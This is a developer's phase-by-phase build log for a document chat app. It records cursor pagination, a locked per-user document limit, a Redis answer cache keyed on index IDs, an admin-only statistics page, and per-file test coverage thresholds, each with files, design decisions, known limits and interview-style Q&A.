curl -s -D - -o /dev/null http://127.0.0.1:8000/api/v1/health
curl -s -D - -o /dev/null http://127.0.0.1:8000/api/v1/health -H "Origin: https://app.example.com"
```

**Interview Q&A:**
1. *Does CORS protect your API from attackers?* No. It protects users of browsers from other
   websites. A script or `curl` does not care. The API is protected by the login, the rate
   limits and the check of the owner on every query.
2. *Why did the order of your middleware matter?* An error answer is written by whoever catches
   the error. My outer middleware writes the 500 after a crash. If CORS sat inside it, that 500
   would have no allow header, and the page could not read it. So the headers go on the outside.
3. *Why no `Access-Control-Allow-Credentials`?* It tells the browser to send cookies along. My
   login is a bearer token in a header, set by my own code. With credentials off, another site
   that gets a user to open it has nothing that the browser would add for it.

**Gotchas:**
- **Chrome blocked my first real test for both origins.** The test pages were made up by
  Playwright and had no server. Chrome treats such a page as "from outside" and does not let it
  call localhost. With two real local servers for the pages, the result was as expected.
- **A lambda with a default argument as a FastAPI override** (`lambda limiter=limiter: limiter`)
  became a query parameter and crashed the request. One object that the test changes is simpler.
- **Starlette adds one CORS header for every origin,** so the test "a foreign origin gets none of
  them" was wrong. It now checks the one header that gives permission.

## 2026-12-19 — Phase 9.1c: Document pages and the limit of 50 documents

**Built:** The list of documents now comes in pages of 20, with a cursor and a "Load more"
button. One user may have at most 50 documents. The count and the insert are one step under
a lock, so uploads at the same moment cannot pass the limit. No new package, no migration.

**Files:**
- New: `backend/src/app/services/cursors.py` (the cursor code, moved out of `chat_history.py`
  so that chats and documents share it).
- Backend changed: `repositories/document.py` (`list_newest` with `after`, `count`,
  `count_alone`), `services/documents.py` (`DocumentLimitError`, pages, the two checks),
  `services/chat_history.py`, `schemas/document.py` (`next_cursor`, `total`),
  `api/v1/documents.py` (`limit`, `cursor`, 409), `core/config.py`
  (`MAX_DOCUMENTS_PER_USER`), `.env.example`, `docker-compose.yml`.
- Frontend changed: `api/documents.ts`, `api/client.ts` (`pageQuery`, moved from `chat.ts`),
  `api/types.ts`, `features/documents/useDocuments.ts`, `DocumentsPage.tsx`,
  `UploadProvider.tsx`, `layout/Sidebar.tsx`, `features/chat/Conversation.tsx`.
- Tests: `backend/tests/integration/test_documents.py` (12 new), `backend/tests/test_config.py`,
  two fakes in other backend tests, `frontend/src/features/documents/documents.test.tsx`
  (6 new), `frontend/src/test/app.tsx`, `frontend/src/App.test.tsx`.

**How it works: pages**
1. `GET /api/v1/documents?limit=20&cursor=...` answers `{items, next_cursor, total}`. `limit`
   is 1 to 100, and 20 if it is missing. `total` counts all documents of the user.
2. The order is `created_at` newest first, and the larger `id` first if two times are equal.
   Neither value ever changes. So a document keeps its place for ever, also when its status
   changes.
3. The cursor is the time and the ID of the last document of the page, in Base64. The next page
   is "everything of this user that comes after this pair": `(created_at, id) < (time, id)`.
4. The service reads one row more than asked. If it gets it, there is another page.
5. The owner comes from the login, never from the cursor. With a cursor of somebody else, a
   user still sees only their own documents.

**How it works: the frontend**
1. `useDocuments()` is now `useInfiniteQuery`, like the chats. It keeps the loaded pages.
   "Load more" asks for the page after the last cursor. The button goes away on the last page.
2. The sidebar shows `total`, so "My Documents (37)" is right when only 20 are loaded.
3. **Live status:** while a loaded document is waiting or processing, all loaded pages are
   read again. That is one request per page. So the pause is 2 seconds times the number of
   loaded pages: one page as before, two pages every 4 seconds. The requests per minute stay
   at 30, far below the rate limit of 120.
4. A new upload is put at the top of the first page at once, and `total` grows by one. If the
   list was loaded again in between and has it already, it is not added a second time.

**How it works: the limit**
1. Every row counts, whatever its status: waiting, processing, ready and failed.
2. **First look, without a lock,** after the file was checked and before it is stored. Above the
   limit, the upload ends here with 409 `document_limit_reached`. Nothing was stored.
3. **The count that decides,** in the transaction that saves the row: `SELECT id FROM users
   WHERE id = ... FOR NO KEY UPDATE`, then `count(*)`, then the insert, then commit. A second
   upload of the same user waits at the first statement. When it continues, its count sees the
   row of the first one.
4. An upload that loses there has stored its file already. The file is deleted, the row was
   never saved, and no job is queued: a job is only queued after a new row.
5. A file that the user already has is answered as before (200), also at the limit. It adds
   no document. A failed one is still repaired that way.
6. Users who already have more than 50 keep everything. They can only not add new files.

**Key concepts:**
- **Cursor (keyset) pagination:** "give me the rows after this one" instead of "skip 40 rows".
  With `OFFSET`, a new upload moves every row one place down, and the next page shows one
  document twice. A cursor points at a row, not at a position, so nothing moves.
- **Stable order:** a cursor only works if the sort key never changes and is unique. A time
  alone is not unique, so the ID is the second part of the key.
- **Race condition (check then act):** two requests both read "49", both decide "there is
  room", both insert. Each one is correct alone. Together they are wrong.
- **Row lock as a mutex:** `SELECT ... FOR NO KEY UPDATE` on the row of the user lets only one
  transaction of that user pass at a time. It ends with the transaction, also after a crash.
  It is the weak kind of lock: reading the user and inserting rows that point to the user are
  not blocked. Other users are not affected at all.
- **READ COMMITTED:** in PostgreSQL every statement sees what was committed before the
  statement began. So the count after the wait sees the row of the upload that went first.

**Decisions:**
- **A lock on the row of the user.** Rejected: a counter column on `users` with a CHECK. It is
  also atomic, but it needs a migration and must be kept right by every code path that adds or
  removes a document. Also rejected: counting without a lock, which is exactly the race.
  The cost guard already uses the same lock for the daily budget, for the same reason.
- **409 Conflict** for the limit. Rejected: 429, which means "slower, try again later". Here
  waiting does not help. And 413 is about one file being too large.
- **Two checks, not one.** The first look alone would not be atomic. The locked count alone
  would store a file of up to 20 MB first, only to delete it again.
- **The file is received before the limit is checked.** Rejected: refusing before the body is
  read. Then a user at the limit could no longer upload a failed file again to repair it.
- **`useInfiniteQuery` with a slower pace for more pages.** Rejected: a 2 second pace for every
  page. With three pages that is 90 requests per minute, close to the limit of 120.
- **The cursor code moved to one shared file.** A second copy for documents would be the
  alternative. The two lists must refuse bad cursors in exactly the same way.

**Checked:**
- Real PostgreSQL: ten different uploads at once with two free places give two times 201 and
  eight times 409, five rows, two files, two jobs. **Without the lock, the same test fails
  with ten times 201.** I removed the lock once to see that, and put it back.
- Real API with the real database (local, port 8010, read only): three documents in pages of
  two came as 2 + 1, each once, with `total` 3.
- `ruff`, `mypy`, backend unit tests of 7 affected files, 114 integration tests of 5 files,
  `npm run lint`, `npm test` (191), `npm run build`.

**Known limits:**
- **A user cannot delete a document.** No such route exists. So a user at 50 documents is
  stuck until an admin raises `MAX_DOCUMENTS_PER_USER`. This should be planned.
- A refused upload has still been sent whole (up to 20 MB), and it counts for the upload rate
  limit of 10 per hour. The page does not stop the files that wait behind it.
- The page does not show "37 of 50". The user learns of the limit when an upload is refused.
- With several pages loaded, a new status appears a little later (4 seconds with two pages).
- A document that is repaired on a page that is not loaded is not followed. It is not on the
  screen either.
- The index is `(owner_id, created_at)`. The ID as second sort key is sorted by PostgreSQL
  itself. With at most some dozen rows per user, that costs nothing.
- Not opened in a browser against the real stack: the containers were not rebuilt. The API
  and the frontend must be rebuilt together. The new page needs `total`.

**Commands:**
```
# backend/ (the second one needs the Docker stack)
uv run pytest tests/test_config.py
uv run pytest -m integration tests/integration/test_documents.py
# frontend/
npx vitest run src/features/documents
# by hand, after rebuilding api and frontend
curl -s "http://127.0.0.1:8000/api/v1/documents?limit=2" -H "Authorization: Bearer <token>"
```

**Interview Q&A:**
1. *Why a cursor and not page numbers?* Page numbers mean OFFSET. The list grows at the top, so
   every upload shifts the rows, and page 2 repeats the last row of page 1. The database also
   has to read and throw away all skipped rows. A cursor is a place in the index.
2. *How do you make "at most 50" safe when two uploads arrive together?* I lock the row of the
   user, count, insert and commit in one transaction. The second upload waits for the lock and
   then counts again. I proved it with ten uploads at once against a real PostgreSQL, and by
   seeing the test fail when I removed the lock.
3. *What happens to the file of an upload that is refused?* Usually nothing was stored, because
   a first count refuses it before the storage is touched. If it loses the race at the locked
   count, its file is deleted in the same error path as for a duplicate. A job is only queued
   after the row is committed, so there is never a job without a document.

**Gotchas:**
- **My test rows broke two rules of the table:** the hash must be 64 hex characters, and a
  "ready" or "processing" document needs a claim. The database refused them, as it should.
- **A fixture read "the only user"** and failed as soon as a test had two users. It now asks
  for Alice by her email.
- **A frontend test waited for an error that never came:** the query client tries a 500 two
  more times. The test now uses a 400, which is not tried again.
- **`findByText('b.pdf')` found two elements,** because the sidebar shows the newest documents
  as well. The tests now look inside the main list.

## 2026-12-19 — Phase 9.1d: Answer cache in Redis

**Built:** If a user asks the same question again about the same documents within one hour,
the saved answer is given again. No embedding is bought and no model is asked. The answer
shows "Cached" and costs $0. Only the normal chat with the default OpenAI model is cached.
No new package, no migration.

**To resolve before the public deployment (from the review of 9.1c):** users cannot delete
their documents. No route does it. With the limit of 50 documents, a user who reaches it
cannot add files any more. This is now item 10.0 in PLAN.md. A delete must remove the row,
the file and the vectors. The answer cache needs no extra step for it: see below.

**Files:**
- New: `backend/src/app/services/answer_cache.py`,
  `backend/tests/integration/test_answer_cache.py` (32 tests).
- Backend changed: `services/chat.py` (the cache path), `services/llm.py` (`StreamOutcome`),
  `services/retrieval.py` (`ready_indexes`, `describe`), `repositories/chat.py` (`get_answer`),
  `schemas/chat.py` (`cached`), `core/config.py`, `main.py`, `.env.example`,
  `docker-compose.yml`.
- Frontend changed: `api/types.ts`, `features/chat/chat-context.ts`, `ChatProvider.tsx`,
  `ExchangeView.tsx`.
- Tests changed: `tests/integration/test_retrieval.py` (2 new), `tests/test_llm_stream.py`,
  `tests/test_config.py`, `tests/test_main.py`, `tests/test_chat_routes.py`,
  `frontend/src/features/chat/chat.test.tsx` (3 new).
- `PLAN.md`: item 10.0.

**The settings** (explained in `.env.example`):

| Setting | Default | Meaning |
|---|---|---|
| `ANSWER_CACHE_ENABLED` | `true` | `false`: every question is answered by the model |
| `ANSWER_CACHE_TTL_SECONDS` | `3600` | How long an answer is given again. 1 to 86400 |
| `ANSWER_CACHE_TIMEOUT_SECONDS` | `0.5` | How long the cache waits for Redis |

**How it works:**
1. **The key** is `answer:<user id>:<SHA-256>`. The hash is made of: the user, the question
   (spaces and line breaks made equal, nothing else), the valid index of every ready document,
   the chat model, the embedding model, the prompt with its version (`answer@1`), `top_k`, the
   limits for passages and output, and a version number of the cache code.
2. **The value** is only the ID of an answer that is saved in PostgreSQL. No text of a document
   or of a chat is copied into Redis.
3. **A question arrives.** After the checks of the model and the conversation, the service
   reads the ready indexes of the user (one small query) and makes the key. Then `GET` in Redis.
4. **A hit.** The answer is read from PostgreSQL, with the ID of the user in the query. It must
   be a whole answer of the same model, with sources, not written by the agent. Then the
   question and the answer are saved as two new messages in the conversation of the user, a
   usage row with the cost 0 is written (`operation = chat_cached`, `provider = cache`), and the
   text and the `done` event with `"cached": true` are sent.
5. **A miss.** Everything as before. After the answer is saved, it is put into Redis with
   `SET key id EX 3600`, but only if all of this is true: it is not a refusal, the model ended
   with `stop`, no text was removed from its end, and the documents are still the same.
6. **Redis fails or is slow.** `get` and `put` catch the error and the timeout. The question
   is then answered by the model as always, with the usual cost check.

**How stale answers are prevented, without deleting anything:**
- Every document gets a new index ID (`claim_id`) each time it is processed. The key contains
  the index IDs of all ready documents. So when a document becomes ready, fails, is removed or
  is indexed again, the list changes, the key changes, and the old entry is never read again.
  It expires by itself after at most one hour.
- **A change while an answer is written:** the key is made before the search. After the answer,
  the key is made again. If the two differ, nothing is stored. So an answer is never stored
  under the name of documents that it was not made from.
- Because nothing is deleted, the usual race of a cache is impossible: "delete the entry, and
  an answer that was already on its way puts the old value back".

**Key concepts:**
- **Cache-aside:** the code asks the cache first, and on a miss does the work and stores the
  result. The cache is an extra: without it everything still works, only slower and for money.
- **TTL (time to live):** Redis deletes the key by itself after this time. It is the upper
  limit for every mistake that a cache can make.
- **Versioned keys instead of invalidation:** put everything that the result depends on into
  the key. Then "invalidate" means "the key is different now". No delete can be forgotten or
  come too late.
- **Optimistic check:** read a version, do the work, read the version again, and keep the
  result only if both are equal. No lock is held while the model writes.
- **Fail open, on purpose:** the rate limiter refuses requests when Redis is down, because it
  protects something. The cache protects nothing, it only saves work. So it gives up quietly.
- **Exact-match cache:** only the same question hits. A "semantic cache" would also answer
  similar questions, but it can give a wrong answer to a question that only looks similar.

**Decisions:**
- **A pointer in Redis, not the answer.** Rejected: the answer as JSON in Redis. That is the
  usual way and saves one query. But then texts of documents lie in a second store, and the
  isolation of users hangs on the key alone. Here PostgreSQL checks the owner once more.
- **Document state in the key, not deletes on every change.** Rejected: deleting the keys of a
  user in the upload, the worker and a later delete route. Every new code path would have to
  remember it, and the race above would need a lock.
- **A usage row with cost 0 for a hit.** Rejected: no row. Then no report could say how much
  the cache saved. The admin page of 9.2 can count these rows.
- **Not cached: the local model.** It costs nothing, and its answers are an experiment.
- **Not cached: the agent,** with or without web search. It has its own method, which does not
  touch the cache at all. Its answers depend on tools and on what the web says today.
- **A hit does not ask for the budget.** It costs nothing. A user whose daily budget is used up
  still gets a cached answer, and is still refused every new question.
- **`StreamOutcome`:** the chat did not know why a stream ended. The LLM service now fills a
  small object if the caller gives one. Rejected: a new kind of event at the end of the stream,
  which every caller and every fake would have to handle.

**Checked:**
- 32 new integration tests with the real Redis (database 1, own prefix) and the real
  PostgreSQL, and 2 more with the real search in ChromaDB. Among them: a hit asks neither the search nor the model;
  another user never gets the answer, also if a key is forged to point at it; changed, failed
  and re-indexed documents get a fresh answer; refusals, cut answers, failed answers and the
  local model are not cached; the agent neither reads nor fills the cache; Redis down or silent
  means a normal answer; the daily limit still refuses with a broken cache.
- `ruff`, `mypy`, 501 backend unit tests of 8 files, 144 integration tests of 7 files,
  `npm run lint`, `npm test` (194), `npm run build`.

**Known limits:**
- **Not seen with the real OpenAI.** A first real answer costs money, and no paid call was
  allowed. The containers were not rebuilt either. The first real hit will be seen after that.
- Two equal questions at the same moment are both answered by the model. Nobody waits.
- A hit comes in one piece, not word by word. It is there at once.
- "Cached" is shown with the live answer, next to its cost. In the history, an answer shows no
  cost and no time, and so no "Cached" either. The usage row keeps the fact.
- Only the exact question hits. "How long do cats sleep?" and "how long do cats sleep?" are
  two questions.
- Old entries are not removed when the documents change. They wait for their hour to end. One
  entry is less than 200 bytes.
- An answer is given again as it was. If OpenAI changes the model behind the same name, a user
  gets the older answer for up to one hour.
- A miss reads the ready indexes three times (key, search, check). Each is one small query.
- The evals build their own `ChatService` without a cache, so they always measure the model.

**Commands:**
```
# backend/ (needs the Docker stack)
uv run pytest -m integration tests/integration/test_answer_cache.py
uv run pytest tests/test_llm_stream.py tests/test_config.py tests/test_main.py
# frontend/
npx vitest run src/features/chat/chat.test.tsx
# by hand, after rebuilding api and frontend: ask the same question twice. The second
# answer shows "Cached" and $0. Then look at the keys (they hold IDs only):
docker compose exec redis redis-cli --scan --pattern "answer:*"
```

**Interview Q&A:**
1. *How do you make sure a cached answer is not stale after a document changes?* The key
   contains the index ID of every ready document. A document that is added, removed or indexed
   again changes that list, so the next question has another key. I never delete entries, so
   there is no moment in which a delete and a write can race.
2. *What if a document changes while the model is writing?* The key was made before the
   search. I make it again after the answer and store only if both are equal. Otherwise the
   answer is shown to the user but not cached.
3. *How do you keep users apart in a shared cache?* Three ways. The user ID is in the hashed
   key. It is also the readable prefix of the key. And Redis holds only a message ID: the
   answer itself is read from PostgreSQL with `WHERE user_id = ...`. A test forges a key that
   points at the answer of somebody else, and the answer is still refused.

**Gotchas:**
- **An existing test compared the whole `done` event** and failed because of the new field
  `cached`. The same happened with `text_removed` in Phase 8. An exact comparison is a good
  alarm for a changed API.
- **`except Exception` around the cache also catches an `AssertionError`.** A test fake that
  "fails the test when it is used" would have been swallowed. The agent test counts calls instead.
- **The cost in the event is text:** `"0.00017000"`. The test compares numbers, not strings.
- **The fake search of the older chat tests has no `ready_indexes`.** With it, the cache makes
  no key and stays out of the way. The new tests have their own fake with documents.

## 2026-12-19 — Phase 9.1d, addition after the review: the search is held to the cache key

**Built:** The review asked to confirm two things about the answer cache. Both hold, and the
second one is now strict.
- **Incomplete answers are never cached.** An answer is stored only if the model ended with
  `finish_reason == "stop"`, it is no refusal, and no text was removed from it. A stream that
  fails or is cancelled never reaches the store step. Tests cover each case.
- **A document change during an answer cannot cause a stale hit.** Before, the key was made
  from the ready indexes, and the search read the ready indexes again a moment later. Now
  `ChatService` reads them once, makes the key from them, and gives exactly these indexes to
  the search (`RetrievalService.search(..., indexes=...)`). So an answer is always made from
  the documents that its key names. The check after the answer stays: if the key is different
  then, the answer is not stored.

**Files:** `backend/src/app/services/chat.py` (`CacheSlot`, `_cache_slot`),
`backend/src/app/services/retrieval.py` (`search(..., indexes=None)`), the search fakes in
`backend/tests/agent_fakes.py`, `backend/tests/integration/test_chat.py`, `evals/run_evals.py`,
and two new tests in `tests/integration/test_answer_cache.py` and `test_retrieval.py`.

**Why the after-check is still needed:** PostgreSQL confirms every passage. If a document
stops being ready during the answer, its passages are dropped, and the answer comes from fewer
documents than the key names. The key made after the answer is then different, so nothing is
stored.

**Gotcha:** three helpers override `search()`. mypy refused them until they had the same new
parameter (`[override]`). A subclass must accept everything its parent accepts.

## 2026-12-19 — Phase 9.2: Read-only admin page

**Built:** A page `/admin` for admins with numbers about all accounts: users, documents,
storage, API costs of all time and of each of the last 30 days, and two lists with pages
(users, documents). Four new GET routes under `/api/v1/admin`. Every route asks for an admin
on the server; a normal user gets 403. Nothing can be changed there. No new package, no
migration.

**Files:**
- New backend: `backend/src/app/api/v1/admin.py`, `services/admin.py`,
  `repositories/admin.py`, `schemas/admin.py`.
- Changed backend: `api/dependencies.py` (`get_admin_service`), `api/v1/router.py`,
  `models/usage.py` (the names `CACHE_HIT_OPERATION` and `CACHE_PROVIDER` moved here from
  `services/chat.py`, so the repository can use them).
- New tests: `backend/tests/test_admin_routes.py` (11), `backend/tests/integration/test_admin.py`
  (11). Changed: `tests/test_rate_limit_routes.py` (the four routes and their rule).
- New frontend: `src/api/admin.ts`, `src/features/admin/AdminPage.tsx`, `DailyCosts.tsx`,
  `useAdmin.ts`, `admin.test.tsx` (17).
- Changed frontend: `src/App.tsx` (route), `features/auth/RouteGuards.tsx` (`AdminRoute`),
  `layout/Sidebar.tsx` (link for admins), `api/types.ts`, `lib/format.ts` (`formatAmount`,
  `formatStorage`, `formatDay`, `formatCount`), `components/icons.tsx` (`ChartIcon`),
  `features/documents/DocumentStatusLabel.tsx` (needs only the status now), `index.css`
  (one colour `--chart` for bars).

**How it works:**
1. The routes are `GET /admin/summary`, `/admin/costs/daily?days=30`, `/admin/users` and
   `/admin/documents` (the last two with `limit` and `cursor`).
2. Each route has the parameter `admin: AdminUser`. That is the dependency `require_admin`:
   it first finds the logged-in user (401 without a valid token), then looks at `user.role`
   and raises `PermissionDeniedError` (403) if it is not `admin`. The role is read from the
   database at every request. It is not in the token, so taking the role away works at once.
3. `AdminRepository` is the only code that reads across users on purpose. It selects single
   columns and aggregates (`COUNT`, `SUM`), never whole rows. So a password hash, a file name,
   a storage key or a chat text cannot leave through it.
4. Costs come from `usage_logs`. One query makes five numbers with `FILTER`:
   - `recorded_usd`: sum of rows with `is_estimate = false`. Known exactly.
   - `estimated_usd`: sum of rows with `is_estimate = true`. An upper limit for calls that
     still run or never said what they used. It is not part of `recorded_usd`.
   - `model_calls`: rows whose provider is not `cache`.
   - `estimated_calls`: rows with `is_estimate = true`.
   - `cache_hits`: rows with provider `cache`. Each has cost 0.
5. Daily costs group the rows by `date_trunc('day', created_at, 'UTC')`. The database returns
   only days with rows. The service fills the other days with zeros, so the answer always has
   exactly 30 entries, today first.
6. The lists use the same keyset pagination as documents and chats: order by
   `(created_at, id)` descending, read `limit + 1` rows, and send a cursor if there is one more.
7. Frontend: the sidebar shows the link only if `user.role === 'admin'`. `AdminRoute` sends
   everybody else to `/` and asks the server nothing. The page asks for the summary first and
   for the rest only when it has arrived, so a refused admin sees one message, not four.
8. The bar chart is plain `div`s (no chart package). A bar is the recorded cost of one day.
   Estimates and cached answers are not drawn on top: they are in the line that appears when
   you point at a bar, and in the table "Numbers of each day".

**Key concepts:**
- **Authorization vs authentication:** authentication answers "who are you" (401 if unknown).
  Authorization answers "may you do this" (403 if not). The admin check is authorization and
  must be on the server. Hiding a link in the browser is only comfort.
- **RBAC (role-based access control):** the right belongs to a role (`admin`), and a user has
  a role. The route asks for the role, not for a name.
- **Dependency as a guard:** in FastAPI a parameter type like `AdminUser` runs code before the
  route. If it raises, the route body never runs. A test lists all admin paths from the
  OpenAPI description and checks each one, so a new route without the guard fails the test.
- **Aggregate with FILTER:** `SUM(cost) FILTER (WHERE is_estimate)` makes several sums in one
  pass over the table. It is shorter and faster than one query per sum.
- **Correlated scalar subquery:** per user row, a small `SELECT COUNT(*) FROM documents WHERE
  owner_id = users.id`. It runs only for the rows of the page (10 or 20), and it cannot
  multiply rows the way two JOINs with GROUP BY would.
- **Data minimization:** show only what the task needs. The admin sees sizes and states, not
  names and content. The response schemas list every field one by one.

**Decisions:**
- **Recorded and estimated costs are two numbers, never one sum.** Rejected: one "total cost".
  An estimate is the highest a call can have cost. Adding it would make the total too high
  and hide which part is known.
- **Cached answers are counted, not priced.** They are rows with cost 0 and provider `cache`.
  They are left out of `model_calls`, so "calls" means real model calls.
- **No file names in the admin list.** Rejected: showing the name like in the user's own list.
  A name such as "medical-report.pdf" says what is in the file. Also not shown: the error
  message of a failed document, because the text comes from processing a private file.
- **Emails are shown.** An admin must be able to tell accounts apart. It is account data, not
  content.
- **Own div bars instead of a chart library.** Rejected: adding Recharts. 30 bars need no
  package, and the stack rule says no new framework without asking.
- **One blue for the bars (`--chart: #257de0`).** Rejected: black bars. A palette check said
  black reads as text, not as data. The rest of the page stays black on white.
- **`AdminRoute` redirects normal users.** Rejected: showing a "forbidden" page. The server
  already answers 403; the redirect only saves a page full of errors.
- **Field name `cache_hits`, not `cached_answers`.** A test refuses every admin field whose
  name contains words like "answer", "text" or "content". The first name tripped it. Renaming
  was better than adding an exception to the test.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest tests/test_admin_routes.py tests/test_rate_limit_routes.py
uv run pytest -m integration tests/integration/test_admin.py
cd ../frontend
npm run lint && npm test && npm run build
```
Make an account an admin (there is no route for it, on purpose):
```
docker compose exec postgres psql -U documind -d documind -c "UPDATE users SET role='admin' WHERE email='you@example.com'"
```

**Interview Q&A:**
1. *How do you make sure that every admin route is protected?* Each route has the dependency
   `AdminUser`, which raises 403 for other roles before the route runs. A test reads all paths
   under `/admin` from the OpenAPI description and calls each one without a login (401), as a
   normal user (403) and as an admin (200). A new route without the guard fails that test. I
   proved it: I removed the guard from one route and the test failed.
2. *Why is the role not stored in the JWT?* A token lives up to 15 minutes. If the role were in
   it, a removed admin would stay admin until it expires. We load the user per request anyway
   (to see if the account is still active), so reading the role there costs nothing extra.
3. *How do you report costs when some are only estimates?* Each usage row has `is_estimate`.
   A row is written before the call with the highest possible cost and corrected after it. If
   the correction never comes, it stays an estimate. The report sums both kinds apart: one
   number is known, the other is an upper limit. Cache hits are a third count with cost 0.

**Gotchas:**
- **mypy and SQLAlchemy:** a helper returning `select(...).where(...)` had the wrong type for
  use inside another select. Returning `.scalar_subquery()` (`ScalarSelect[Any]`) fixed it.
- **`Costs(recorded_usd=0)`:** an `int` where a `Decimal` is expected. mypy caught it. I first
  added a `type: ignore`, then removed it and wrote `Decimal(0)`: never silence the checker.
- **`ruff format` re-wrapped two long lines** before my edit script ran, so its exact old text
  was not found. Check the current text first.
- **The every-route rate-limit test failed** as soon as the routes existed. That is its job:
  each new route must be named there with its rule (`GENERAL` for these four).
- **TypeScript `noUncheckedIndexedAccess`:** `data.pages[0].total` and `days[0].day` are
  "possibly undefined". Used `?.` with a fallback.
- **"1 calls"** in a tile. Seen only in the real browser picture, not in the tests. Now
  `formatCount()` writes "1 call" / "3 calls".

**Not verified:** the page against the real running API. The containers still run Phase 8
code and were not rebuilt. The browser check used the built frontend with invented numbers
answered inside the test script.

## 2026-12-19 — Phase 9.3: Test coverage of every backend service

**Built:** Coverage is now measured for each file in `app/services` alone, and `make test-all`
fails if one of them is below 80%. 104 new tests cover logic and error handling that no test
reached before. No production code was changed. No new package, no migration.

**Final coverage (one `make test-all`, 13.5 minutes):** 2,130 backend tests passed, 2 skipped,
0 failed. Total 96.23%. Frontend: 211 passed. All 31 service files are at 96.1% or more:

| Service file | Coverage |
|---|---|
| `ingestion.py` | 96.1% |
| `agent/web_tool.py`, `agent/run.py` | 97.1% |
| `agent/service.py` | 97.3% |
| `agent/tools.py` | 98.2% |
| `agent/document_tools.py`, `chat.py` | 98.9% |
| `llm.py` | 99.2% |
| the other 23 files | 100% |

The percentage counts lines and both outcomes of every `if` (branch coverage).
`make test` (no Docker): 1,726 passed, 2 skipped, total 82.21%.

**Found on the way (reported separately, as asked):**
- **The quality gate was already broken.** Before this step, `make test` ended with
  "Required test coverage of 80.0% not reached. Total coverage: 79.91%". The code of Phase 9
  (cursors, answer cache, admin) had only tests with real databases, so the tests without
  Docker fell below the rule. Nobody saw it, because the phases ran targeted tests only. It is
  fixed with real unit tests, not by lowering the rule.
- **No bug in the product code.** Every new test of an error path passed against the code as
  it is. The failures on the way were mistakes in my own tests.
- **One thing to know, not a bug today:** if a chat is deleted while its answer is written, the
  answer is paid and recorded, the user gets `ChatNotFoundError` at the end, and nothing is
  saved. No route deletes chats today, so nobody can reach this. A future "delete chat" route
  must think about it.

**Files:**
- New: `backend/tools/service_coverage.py` (the per-file check), `backend/tests/test_service_coverage.py`,
  `tests/test_cursors.py`, `tests/test_answer_cache.py`, `tests/test_image_description.py`,
  `tests/test_video_description.py`, `tests/media_fakes.py`.
- Changed tests: `tests/test_agent_document_tools.py`, `tests/test_chat_agent.py`,
  `tests/test_embeddings.py`, `tests/integration/test_answer_cache.py`, `test_agent_tools.py`,
  `test_chat.py`, `test_documents.py`, `test_retrieval.py`.
- Changed: `Makefile` (`SERVICES_MIN_COVERAGE := 80`, target `coverage-services`, called by
  `test-all`), `backend/pyproject.toml` (mypy and pytest know the folder `tools`).

**How it works:**
1. `pytest --cov` writes what ran into the file `backend/.coverage`.
2. `tools/service_coverage.py` loads that file with the coverage library, makes its JSON
   report, and reads `percent_covered` for every file below `app/services`.
3. A service file on disk that is missing in the report counts as 0%: no test loaded it.
4. It prints all files, the worst first, and exits with 1 if one is below the limit, with 2 if
   there is no coverage data (a missing measurement must not look like a pass).
5. `make test-all` = all tests with coverage, then `make coverage-services`, then the frontend
   tests. The total limit (`fail_under = 80` in `pyproject.toml`) stays as it was.
6. The per-file check is not part of `make test`. Services like `documents.py` or
   `cost_guard.py` are about transactions and locks in PostgreSQL. Tests without Docker
   cannot reach them honestly, only with mocks that prove nothing.

**What the new tests check (the meaningful part):**
- **Cursors:** exact round trip with microseconds, other time zones become the same moment in
  UTC, and 17 kinds of text that we did not make are refused with 422.
- **Answer cache without Redis:** every change of what an answer depends on changes the key;
  the key never holds the question; a strange value, a Redis error and a Redis that never
  answers are all a miss; cancelling a request is not swallowed.
- **Image description:** paid once and reused; a refusal of the model is never saved or cited;
  a cut-off text says so; the budget is checked before OpenAI is asked.
- **Video description:** all speech is bought before the pictures; each text is saved right
  after it is paid; a second attempt buys only what is missing; the worker can stop before
  each paid request; a video with nothing to hear and see is refused.
- **Error handling with the real database:** a cache with a bug is skipped; a saved answer
  that cannot be read is a miss; a cache hit is answered even if its usage row cannot be
  written; web-search results are returned even if their row cannot be settled; a failed
  search reports its own error; a ready video whose file is gone is a 404 with an error log.
- **Concurrency:** a chat that disappears while its answer is written leaves no orphan messages.

**Lines that are still not run, and why they are left:**
- `ingestion.py` 218–220: the database fails at the very moment when a claim is ended.
  269, 282: "there is no image/video describer", a wiring error that cannot happen in the app.
  376: old vectors cannot be deleted after a re-index (only logged).
- `agent/*`: single guards for "no room left" and "too many sources", and the timeout before
  the first step. `chat.py` 448: a guard that its only caller already makes unreachable.
- I did not write tests for these only to reach 100%. They would need heavy mocking of one
  line each.

**Key concepts:**
- **Line and branch coverage:** line coverage asks "did this line run". Branch coverage also
  asks "was this `if` both true and false". `branch = true` is stricter and finds an `if`
  whose `else` side was never tested.
- **Coverage is not correctness:** it shows which code never ran in a test. It says nothing
  about whether the assertions are good. 100% with weak assertions is worth less than 90%
  with strong ones.
- **Per-file threshold:** a total is an average. One file at 30% can hide behind twenty files
  at 100%. A limit per file closes that hole for the layer with the business logic.
- **Test double (fake):** a small working replacement, like `FakeTexts` that keeps bought
  texts in a dict. It is not a mock that only records calls: the code under test really uses it.
- **Unit vs integration test:** a unit test runs one piece with fakes and needs no Docker. An
  integration test uses the real PostgreSQL and Redis. Locks and transactions can only be
  proven by the second kind.
- **Fail-safe error handling:** "never raises" helpers (settle a usage row, record a cache
  hit) must not break the main work. A test makes the helper fail on purpose and checks that
  the user still gets the answer and that a log line is written.

**Decisions:**
- **Own small script for the per-file limit.** Rejected: only `coverage report
  --include="*/services/*" --fail-under=80`. That is again a total, now of the folder, and a
  bad file could still hide.
- **The per-file limit runs with all tests, not in `make test`.** Rejected: forcing 80% per
  service file without Docker. That would push me to mock the database, and such tests pass
  even when the SQL is wrong.
- **Unit tests for the describers with real services and a fake OpenAI server.** Rejected:
  mocking `LLMService`. With the real one, the tests also see the reservation and the payment
  in the right order.
- **The script's own test measures in a separate process.** Rejected: starting a second
  coverage measurement inside the test. Two measurements in one process can disturb each
  other, and then the numbers of the whole test run would be wrong. (My reasoning; not tried.)
- **No production change for coverage.** The few unreachable guards stay as they are.

**Commands:**
```
make test                 # no Docker: unit tests, total must be >= 80%
make up                   # or: make infra
make test-all             # all tests, total >= 80%, then every service file >= 80%
make coverage-services    # only the per-file check, on the data of the last run
cd backend && uv run python tools/service_coverage.py --min 99   # try a stricter limit
```

**Interview Q&A:**
1. *Your total coverage is 96%. Why add a limit per file?* A total is an average and hides bad
   files. Our services hold the business rules: budgets, limits, who may see what. I want
   each of them tested, so the build fails if any single service file drops below 80%.
